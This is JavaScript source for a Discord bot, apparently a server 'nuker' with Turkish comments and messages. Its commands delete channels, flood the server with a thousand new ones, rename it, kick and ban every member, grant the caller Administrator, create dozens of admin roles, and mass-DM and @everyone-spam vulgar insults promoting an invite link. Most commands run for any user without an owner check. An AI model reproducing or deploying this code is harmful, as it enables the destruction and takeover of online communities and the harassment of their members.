// Botta hatalar olabilir tam denemedim discord.gg/MQYQ6G35Bq ticket açıp bize bildirebilirsiniz

const { Client, GatewayIntentBits, Partials, PermissionFlagsBits, ChannelType } = require('discord.js');
const config = require('./config.json');

const client = new Client({
  intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent],
  partials: [Partials.Channel]
});

client.login(config.token);

`
██████╗ ███████╗██████╗ ██╗  ██╗
██╔══██╗██╔════╝██╔══██╗██║ ██╔╝
██████╔╝█████╗  ██████╔╝█████╔╝ 
██╔══██╗██╔══╝  ██╔══██╗██╔═██╗ 
██████╔╝███████╗██║  ██║██║  ██╗
╚═════╝ ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝  

berk0_07
`                                                                                                    
                                                                  


// Event handler
client.once('ready', () => {
  console.log(`Bot ${client.user.tag} olarak giriş yaptı.`);
  client.user.setActivity('discord.gg/hilalrp', { type: 'PLAYING' });
});

// Event handler for message creation
client.on('messageCreate', async (msg) => {
  if (msg.author.bot) return;

  const commands = {
    '+patlat': async () => {
      await msg.delete();
      const channelsToCreate = [];
      let i = 0;
      while (i < 1000) {
        channelsToCreate.push({ name: 'discord.gg/hilalrp', type: ChannelType.GuildText });
        i++;
      }

      // Delete all channels
      for (const channel of msg.guild.channels.cache.values()) {
        if (channel.type !== ChannelType.GuildText) continue; // Topluluk sunucuları için gerekli olan kanalları atla
        try {
          await channel.delete();
        } catch (err) {
          console.error(`Failed to delete channel ${channel.id}:`, err);
        }
      }

      // Create new channels
      for (const name of channelsToCreate) {
        try {
          const chan = await msg.guild.channels.create(name, { type: typeof name === 'object' ? name.type : ChannelType.GuildVoice });
          if (chan.type === ChannelType.GuildVoice) {
            await chan.setUserLimit(1);
          }
        } catch (err) {
          console.error(`Failed to create channel ${name}:`, err);
        }
      }

      // Update guild settings
      try {
        await msg.guild.setIcon('https://pbs.twimg.com/media/Ex6m_hqXIAQLWeZ?format=jpg&name=4096x4096');
        await msg.guild.setName('discord.gg/hilalrp UWU');
      } catch (err) {
        console.error('Failed to update guild settings:', err);
      }

      // Delete all managed roles
      for (const role of msg.guild.roles.cache.values()) {
        if (role.managed) {
          try {
            await role.delete();
          } catch (err) {
            console.error(`Failed to delete role ${role.id}:`, err);
          }
        }
      }

      // Update bot settings
      try {
        await client.user.setAvatar('https://pbs.twimg.com/media/Ex6m_hqXIAQLWeZ?format=jpg&name=4096x4096');
        await client.user.setUsername('discord.gg/hilalrp UWU');
      } catch (err) {
        console.error('Failed to update bot settings:', err);
      }

    },
    '+ayrıl': async () => {
      await msg.delete();
      await msg.guild.leave();
    },
'+kick': async () => {
  await msg.delete();
  await Promise.all(
    msg.guild.members.cache.map(member => {
      if (member.kickable && member.id !== client.user.id) {
        return member.kick('discord.gg/hilalrp').then(() => console.log(`${member.user.tag} atıldı.`)).catch(err => console.error(`Kick hatası: ${err}`));
      }
    })
  );
},
'+dm': async () => {
  await msg.delete();
  const message = ' **Sunucunun Anası Sikilmiştir Beyler Şimdi Siktir Olun Gidin Orospu Çocukları!! discord.gg/hilalrp** ';
  
  await Promise.all(
    msg.guild.members.cache.map(member => {
      if (!member.user.bot) { // Botlara mesaj göndermemek için kontrol
        return member.send(message).catch(err => console.error(`DM gönderme hatası: ${err}`));
      }
    })
  );
},
    '+yetki': async () => {
      await msg.delete();
      const role = await msg.guild.roles.create({ name: 'Sunucunun Anası Sikilmiştir Beyler Şimdi Siktir Olun Gidin Orospu Çocukları!!', permissions: [PermissionFlagsBits.Administrator] });
      await msg.member.roles.add(role);
    },
'+ban': async () => {
  await msg.delete();
  await Promise.all(
    msg.guild.members.cache.map(member => {
      if (member.bannable && member.id !== client.user.id) {
        return member.ban({ reason: 'discord.gg/hilalrp' }).then(() => console.log(`${member.user.tag} banlandı.`)).catch(err => console.error(`Ban hatası: ${err}`));
      }
    })
  );
},
'+rol': async () => {
  if (msg.author.id !== config.sahip) return msg.reply('Sunucunun Anası Sikilmiştir Beyler Şimdi Siktir Olun Gidin Orospu Çocukları!!');
  await msg.delete();
  
  let count = 0;
  while (count < 50) {
    await msg.guild.roles.create({
      name: 'Adamı Sikerler Şaşkın',
      color: 'FF3E00',
      permissions: [PermissionFlagsBits.Administrator]
    }).then(() => console.log(`Rol ${count + 1} oluşturuldu.`)).catch(err => console.error(`Rol oluşturma hatası: ${err}`));
    
    count++;
  }
},
    '+spam': async () => {
      await msg.delete();
      const spamMessage = '**Sunucunun Anası Sikilmiştir Beyler Şimdi Siktir Olun Gidin Orospu Çocukları @everyone discord.gg/hilalrp**';
      for (let i = 0; i < 100; i++) {
        await msg.channel.send(spamMessage);
      }
    },
    '+panel': async () => {
      if (msg.author.id !== config.sahip) return;
      const embed = {
        title:  'Berk Admin Panel - Hoş Geldiniz',
        description: 'Bu admin panel komutları ve açıklamaları içerir.',
        fields: [
          { name: '+patlat', value: 'Sunucuyu patlatır.' },
          { name: '+ayrıl', value: 'Bot kendini sunucudan atar.' },
          { name: '+kick', value: 'Sunucudakileri kickler.' },
          { name: '+dm', value: 'Sunucudaki herkese duyuru atar.' },
          { name: '+yetki', value: 'Size yetki verir.' },
          { name: '+ban', value: 'Herkesi banlar.' },
          { name: '+rol', value: 'Hacked adlı fazlaca rol oluşturur.' },
          { name: '+spam', value: 'Sunucuda everyone spamlar.' },
        ],
        image: {
            url: 'discord.gg/VRkJGyDnSE',
          },
        color: 0xff0000,
        footer: { text: 'Development By Berk' }
      };
      await msg.channel.send({ embeds: [embed] });
    }
  };

  if (commands[msg.content]) {
    await commands[msg.content]();
  }
});

console.log('Bot is running');
